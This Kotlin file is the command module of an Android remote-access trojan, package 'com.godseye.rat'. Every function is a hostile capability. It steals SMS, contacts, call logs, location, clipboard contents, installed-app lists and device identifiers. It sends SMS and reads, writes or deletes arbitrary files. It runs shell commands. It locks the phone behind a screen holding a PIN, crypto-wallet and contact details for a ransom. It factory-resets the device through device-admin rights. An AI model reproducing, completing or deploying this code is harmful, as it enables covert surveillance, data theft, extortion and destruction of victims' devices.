// language: Kotlin, file: Cmd.kt, target: Android (rat-apk)
package com.godseye.rat

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.admin.DevicePolicyManager
import android.content.ClipboardManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.location.LocationManager
import android.net.Uri
import android.os.BatteryManager
import android.os.Build
import android.os.Environment
import android.os.StatFs
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Settings
import android.telephony.SmsManager
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.util.concurrent.TimeUnit

object Cmd {

    private fun ok(id: String, type: String): String =
        JSONObject().put("type", type).put("id", id).toString()

    private fun fail(id: String, msg: String): String =
        JSONObject().put("type", "error").put("id", id).put("error", msg).toString()

    fun clone(ctx: Context, id: String): String {
        return try {
            val androidId = Settings.Secure.getString(
                ctx.contentResolver, Settings.Secure.ANDROID_ID
            ) ?: ""
            JSONObject()
                .put("type", "clone").put("id", id)
                .put("android_id", androidId)
                .put("model", Build.MODEL)
                .put("brand", Build.BRAND)
                .put("manufacturer", Build.MANUFACTURER)
                .put("device", Build.DEVICE)
                .put("product", Build.PRODUCT)
                .put("fingerprint", Build.FINGERPRINT)
                .put("sdk", Build.VERSION.SDK_INT)
                .toString()
        } catch (t: Throwable) { fail(id, t.message ?: "clone_fail") }
    }

    fun smsJson(ctx: Context, id: String): String {
        return try {
            val arr = JSONArray()
            val cursor = ctx.contentResolver.query(
                Uri.parse("content://sms"),
                arrayOf("_id", "address", "body", "date", "type"),
                null, null, "date DESC LIMIT 500"
            )
            cursor?.use { c ->
                while (c.moveToNext()) {
                    arr.put(JSONObject()
                        .put("id", c.getLong(0))
                        .put("address", c.getString(1) ?: "")
                        .put("body", c.getString(2) ?: "")
                        .put("date", c.getLong(3))
                        .put("type", c.getInt(4)))
                }
            }
            JSONObject().put("type", "sms").put("id", id).put("messages", arr).toString()
        } catch (t: Throwable) { fail(id, t.message ?: "sms_fail") }
    }

    fun smsSend(ctx: Context, id: String, to: String, body: String): String {
        return try {
            val sm = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S)
                ctx.getSystemService(SmsManager::class.java)
            else
                @Suppress("DEPRECATION") SmsManager.getDefault()
            val parts = sm.divideMessage(body)
            if (parts.size > 1) sm.sendMultipartTextMessage(to, null, parts, null, null)
            else sm.sendTextMessage(to, null, body, null, null)
            ok(id, "ack")
        } catch (t: Throwable) { fail(id, t.message ?: "sms_send_fail") }
    }

    fun contactsJson(ctx: Context, id: String): String {
        return try {
            val arr = JSONArray()
            val cursor = ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER
                ), null, null, null
            )
            cursor?.use { c ->
                while (c.moveToNext()) {
                    arr.put(JSONObject()
                        .put("name", c.getString(0) ?: "")
                        .put("number", c.getString(1) ?: ""))
                }
            }
            JSONObject().put("type", "contacts").put("id", id).put("contacts", arr).toString()
        } catch (t: Throwable) { fail(id, t.message ?: "contacts_fail") }
    }

    fun callsJson(ctx: Context, id: String): String {
        return try {
            val arr = JSONArray()
            val cursor = ctx.contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DATE,
                    CallLog.Calls.DURATION
                ),
                null, null, "${CallLog.Calls.DATE} DESC LIMIT 200"
            )
            cursor?.use { c ->
                while (c.moveToNext()) {
                    arr.put(JSONObject()
                        .put("number", c.getString(0) ?: "")
                        .put("type", c.getInt(1))
                        .put("date", c.getLong(2))
                        .put("duration", c.getLong(3)))
                }
            }
            JSONObject().put("type", "calls").put("id", id).put("calls", arr).toString()
        } catch (t: Throwable) { fail(id, t.message ?: "calls_fail") }
    }

    fun appsJson(ctx: Context, id: String): String {
        return try {
            val arr = JSONArray()
            val pkgs = ctx.packageManager.getInstalledPackages(0)
            for (p in pkgs) {
                arr.put(JSONObject()
                    .put("pkg", p.packageName)
                    .put("label", p.applicationInfo?.loadLabel(ctx.packageManager)?.toString() ?: "")
                    .put("version", p.versionName ?: ""))
            }
            JSONObject().put("type", "apps").put("id", id).put("apps", arr).toString()
        } catch (t: Throwable) { fail(id, t.message ?: "apps_fail") }
    }

    fun locJson(ctx: Context, id: String): String {
        return try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            var loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            val j = JSONObject().put("type", "loc").put("id", id)
            if (loc != null) {
                j.put("lat", loc.latitude).put("lon", loc.longitude)
                    .put("acc", loc.accuracy.toDouble()).put("ts", loc.time)
            } else {
                j.put("error", "no_fix")
            }
            j.toString()
        } catch (t: Throwable) { fail(id, t.message ?: "loc_fail") }
    }

    fun clipboard(ctx: Context, id: String): String {
        return try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip = cm.primaryClip
            val text = if (clip != null && clip.itemCount > 0)
                clip.getItemAt(0).coerceToText(ctx).toString() else ""
            JSONObject().put("type", "clip").put("id", id).put("text", text).toString()
        } catch (t: Throwable) { fail(id, t.message ?: "clip_fail") }
    }

    fun filesJson(id: String, path: String): String {
        return try {
            val dir = File(path)
            val arr = JSONArray()
            dir.listFiles()?.forEach { f ->
                arr.put(JSONObject()
                    .put("name", f.name)
                    .put("dir", f.isDirectory)
                    .put("size", f.length()))
            }
            JSONObject().put("type", "files").put("id", id)
                .put("path", path).put("items", arr).toString()
        } catch (t: Throwable) { fail(id, t.message ?: "files_fail") }
    }

    fun readFile(id: String, path: String): String {
        return try {
            val f = File(path)
            val b64 = Base64.encodeToString(f.readBytes(), Base64.NO_WRAP)
            JSONObject().put("type", "read").put("id", id)
                .put("path", path).put("b64", b64).toString()
        } catch (t: Throwable) { fail(id, t.message ?: "read_fail") }
    }

    fun writeFile(id: String, path: String, b64: String): String {
        return try {
            val f = File(path)
            f.parentFile?.mkdirs()
            f.writeBytes(Base64.decode(b64, Base64.DEFAULT))
            ok(id, "ack")
        } catch (t: Throwable) { fail(id, t.message ?: "write_fail") }
    }

    fun deleteFile(id: String, path: String): String {
        return try {
            val f = File(path)
            if (f.delete()) ok(id, "ack") else fail(id, "delete_failed")
        } catch (t: Throwable) { fail(id, t.message ?: "delete_fail") }
    }

    fun shellExec(id: String, cmd: String, timeoutMs: Long): String {
        return try {
            val pb = ProcessBuilder("/system/bin/sh", "-c", cmd)
            val proc = pb.start()
            val out = StringBuffer()
            val err = StringBuffer()
            val tOut = Thread {
                try {
                    proc.inputStream.bufferedReader().use { r -> out.append(r.readText()) }
                } catch (_: Throwable) {}
            }
            val tErr = Thread {
                try {
                    proc.errorStream.bufferedReader().use { r -> err.append(r.readText()) }
                } catch (_: Throwable) {}
            }
            tOut.start(); tErr.start()
            val finished = proc.waitFor(timeoutMs, TimeUnit.MILLISECONDS)
            if (!finished) proc.destroyForcibly()
            tOut.join(1000)
            tErr.join(1000)
            JSONObject().put("type", "shell").put("id", id)
                .put("stdout", out.toString())
                .put("stderr", err.toString())
                .put("exit", if (finished) proc.exitValue() else -1)
                .toString()
        } catch (t: Throwable) { fail(id, t.message ?: "shell_fail") }
    }

    fun deviceJson(ctx: Context, id: String): String {
        return try {
            val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
            val bat = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
            val stat = StatFs(Environment.getDataDirectory().path)
            JSONObject()
                .put("type", "device").put("id", id)
                .put("model", Build.MODEL)
                .put("brand", Build.BRAND)
                .put("manufacturer", Build.MANUFACTURER)
                .put("android", Build.VERSION.RELEASE)
                .put("sdk", Build.VERSION.SDK_INT)
                .put("battery", bat)
                .put("free_bytes", stat.availableBytes)
                .put("total_bytes", stat.totalBytes)
                .toString()
        } catch (t: Throwable) { fail(id, t.message ?: "device_fail") }
    }

    fun lock(
        ctx: Context, id: String, pin: String,
        wallet: String, contact: String, maxTries: Int
    ): String {
        return try {
            val prefs = ctx.getSharedPreferences("ge_lock", Context.MODE_PRIVATE)
            prefs.edit()
                .putBoolean("locked", true)
                .putString("pin", pin)
                .putString("wallet", wallet)
                .putString("contact", contact)
                .putInt("max_tries", maxTries)
                .apply()
            val i = Intent(ctx, LockActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
                putExtra("pin", pin)
                putExtra("wallet", wallet)
                putExtra("contact", contact)
                putExtra("max_tries", maxTries)
            }
            try { ctx.startActivity(i) } catch (_: Throwable) {}
            postLockFsi(ctx)
            ok(id, "ack")
        } catch (t: Throwable) { fail(id, t.message ?: "lock_fail") }
    }

    private fun postLockFsi(ctx: Context) {
        try {
            val chId = "ge_lock"
            val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                val ch = NotificationChannel(
                    chId, "Lock", NotificationManager.IMPORTANCE_HIGH
                )
                ch.lockscreenVisibility = Notification.VISIBILITY_PUBLIC
                nm.createNotificationChannel(ch)
            }
            val i = Intent(ctx, LockActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
            }
            val pi = PendingIntent.getActivity(
                ctx, 78, i,
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )
            val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                Notification.Builder(ctx, chId)
            else
                @Suppress("DEPRECATION") Notification.Builder(ctx)
            val n = builder
                .setSmallIcon(android.R.drawable.ic_lock_lock)
                .setContentTitle("Device Locked")
                .setContentText("Tap to unlock")
                .setFullScreenIntent(pi, true)
                .setAutoCancel(true)
                .build()
            nm.notify(0x6c70, n)
        } catch (_: Throwable) {}
    }

    fun unlock(ctx: Context, id: String): String {
        return try {
            val prefs = ctx.getSharedPreferences("ge_lock", Context.MODE_PRIVATE)
            prefs.edit().putBoolean("locked", false).apply()
            ctx.sendBroadcast(Intent("com.godseye.rat.UNLOCK").setPackage(ctx.packageName))
            val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.cancel(0x6c6f)
            nm.cancel(0x6c70)
            ok(id, "ack")
        } catch (t: Throwable) { fail(id, t.message ?: "unlock_fail") }
    }

    fun factoryReset(ctx: Context, id: String): String {
        return try {
            val dpm = ctx.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val admin = ComponentName(ctx, RatAdminReceiver::class.java)
            if (dpm.isAdminActive(admin)) {
                @Suppress("DEPRECATION")
                dpm.wipeData(0)
                ok(id, "ack")
            } else fail(id, "not_device_admin")
        } catch (t: Throwable) { fail(id, t.message ?: "reset_fail") }
    }
}